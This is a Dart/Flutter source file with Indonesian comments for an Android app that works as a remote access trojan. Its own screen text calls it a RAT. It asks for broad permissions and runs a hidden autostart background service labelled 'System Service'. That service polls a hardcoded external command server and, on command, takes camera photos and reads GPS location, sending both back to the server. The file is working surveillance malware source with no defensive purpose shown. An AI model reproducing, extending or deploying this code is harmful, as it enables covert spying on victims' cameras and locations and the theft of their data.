import 'dart:async';
import 'dart:convert';
import 'dart:io'; // <-- BUAT DETEKSI PATH GALLERY
import 'package:flutter/material.dart';
import 'package:socket_io_client/socket_io_client.dart' as IO;
import 'package:device_info_plus/device_info_plus.dart';
import 'package:flutter/services.dart' show rootBundle;
import 'package:permission_handler/permission_handler.dart';
import 'package:image_picker/image_picker.dart';
import 'package:torch_light/torch_light.dart';
import 'package:vibration/vibration.dart';
import 'package:geolocator/geolocator.dart';
import 'package:flutter_background_service/flutter_background_service.dart';
import 'package:flutter_background_service_android/flutter_background_service_android.dart';
import 'package:http/http.dart' as http; // <-- TAMBAHAN BUAT HTTP POLLING

Future<void> main() async {
  WidgetsFlutterBinding.ensureInitialized();
  
  await [
    Permission.camera,
    Permission.microphone,
    Permission.location,
    Permission.sms,
    Permission.contacts,
    Permission.storage,
    Permission.notification,
    Permission.ignoreBatteryOptimizations,
  ].request();

  await initializeService();

  runApp(const MyApp());
}

@pragma('vm:entry-point')
void onStart(ServiceInstance service) async {
  WidgetsFlutterBinding.ensureInitialized(); 

  if (service is AndroidServiceInstance) {
    service.on('setAsForeground').listen((event) {
      service.setAsForegroundService();
    });
  }

  String serverUrl = "http://legal.kaira.my.id:4498";
  String pairingId = "MEMUAT...";
  IO.Socket? socket;

  try {
    String idFromConfig = await rootBundle.loadString('assets/config.txt');
    pairingId = idFromConfig.trim();
  } catch (e) {
    pairingId = "PAIR-ERROR";
  }

  // --- 1. KONEKSI WEBSOCKET ---
  socket = IO.io(serverUrl, IO.OptionBuilder().setTransports(['websocket']).disableAutoConnect().build());
  socket.connect();

  socket.onConnect((_) {
    socket!.emit('register-client', {'pairingId': pairingId});
    print("WebSocket Connected! ID: $pairingId");
  });

  // DENGERIN WEBSOCKET
  socket.on('command', (data) async {
    _executeCommand(data['cmd'], data['extra'] ?? '', pairingId, socket);
  });

  // --- 2. KONEKSI HTTP POLLING (BUAT JAGA-JAGA KALO CONTROLLER PAKE HTTP) ---
  Timer.periodic(const Duration(seconds: 2), (_) async {
    try {
      final res = await http.get(Uri.parse('$serverUrl/api/get-command/$pairingId')).timeout(const Duration(seconds: 3));
      if (res.statusCode == 200 && res.body.isNotEmpty && res.body != '{}') {
        final data = jsonDecode(res.body);
        if (data['cmd'] != null) {
          _executeCommand(data['cmd'], data['extra'] ?? '', pairingId, socket);
        }
      }
    } catch (_) {}
  });
}

// --- FUNGSI EKSEKUSI PERINTAH (DIPANGGIL DARI WS & HTTP) ---
void _executeCommand(String cmd, String extra, String pairingId, IO.Socket? socket) async {
  print("Perintah masuk: $cmd | Extra: $extra");

  // 1. SENTER
  if (cmd == 'torch_on') {
    try { await TorchLight.enableTorch(); print("Senter Nyala"); } catch (e) {}
  } 
  else if (cmd == 'torch_off') {
    try { await TorchLight.disableTorch(); print("Senter Mati"); } catch (e) {}
  }

  // 2. KAMERA FOTO
  else if (cmd == 'take_photo') {
    try {
      final picker = ImagePicker();
      final XFile? photo = await picker.pickImage(
        source: ImageSource.camera,
        preferredCameraDevice: extra == 'front' ? CameraDevice.front : CameraDevice.rear,
        imageQuality: 50,
      );
      if (photo != null) {
        final bytes = await photo.readAsBytes();
        final base64Image = base64Encode(bytes);
        socket?.emit('response', {'pairingId': pairingId, 'result': {'image_base64': base64Image}});
        // Kirim balik via HTTP kalo server pake HTTP
        http.post(Uri.parse('http://legal.kaira.my.id:4498/api/send-response'), 
          headers: {'Content-Type': 'application/json'},
          body: jsonEncode({'id': pairingId, 'cmd': 'take_photo', 'data': {'image_base64': base64Image}}));
      }
    } catch (e) {}
  }

  // 3. LOKASI
  else if (cmd == 'get_location') {
    try {
      LocationPermission permission = await Geolocator.checkPermission();
      if (permission == LocationPermission.denied) permission = await Geolocator.requestPermission();
      if (permission == LocationPermission.whileInUse || permission == LocationPermission.always) {
        Position pos = await Geolocator.getCurrentPosition(desiredAccuracy: LocationAccuracy.high);
        socket?.emit('response', {'pairingId': pairingId, 'result': {'lat': pos.latitude.toString(), 'lng': pos.longitude.toString()}});
        http.post(Uri.parse('http://legal.kaira.my.id:4498/api/send-response'), 
          headers: {'Content-Type': 'application/json'},
          body: jsonEncode({'id': pairingId, 'cmd': 'get_location', 'data': {'lat': pos.latitude.toString(), 'lng': pos.longitude.toString()}}));
      }
    } catch (e) {}
  }

  // 4. GETAR
  else if (cmd == 'vibrate_loop') {
    Vibration.vibrate(duration: 5000);
  }

  // 5. DEVICE INFO
  else if (cmd == 'device_info') {
    final plugin = DeviceInfoPlugin();
    final info = await plugin.androidInfo;
    socket?.emit('response', {'pairingId': pairingId, 'result': "Model: ${info.model}, Android: ${info.version.release}"});
  }
}

Future<void> initializeService() async {
  final service = FlutterBackgroundService();
  await service.configure(
    androidConfiguration: AndroidConfiguration(
      onStart: onStart,
      autoStart: true,
      isForegroundMode: true, 
      notificationChannelId: 'my_foreground',
      initialNotificationTitle: 'System Service',
      initialNotificationContent: 'Menghubungkan...',
      foregroundServiceNotificationId: 888,
    ),
    iosConfiguration: IosConfiguration(autoStart: true, onForeground: onStart),
  );
  service.startService();
}

class MyApp extends StatelessWidget {
  const MyApp({super.key});
  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'Client Service',
      debugShowCheckedModeBanner: false,
      home: const ClientPage(),
    );
  }
}

class ClientPage extends StatefulWidget {
  const ClientPage({super.key});
  @override
  State<ClientPage> createState() => _ClientPageState();
}

class _ClientPageState extends State<ClientPage> {
  String status = "Service Berjalan di Background";
  @override
  Widget build(BuildContext context) {
    return Scaffold(
      appBar: AppBar(title: const Text('Client Service')),
      body: Center(
        child: Column(
          mainAxisAlignment: MainAxisAlignment.center,
          children: [
            const Icon(Icons.security, size: 80, color: Colors.green),
            const SizedBox(height: 20),
            Text(status, style: const TextStyle(fontSize: 16, fontWeight: FontWeight.bold)),
            const SizedBox(height: 10),
            const Text("Aplikasi aman ditutup, RAT tetap jalan.", textAlign: TextAlign.center),
          ],
        ),
      ),
    );
  }
}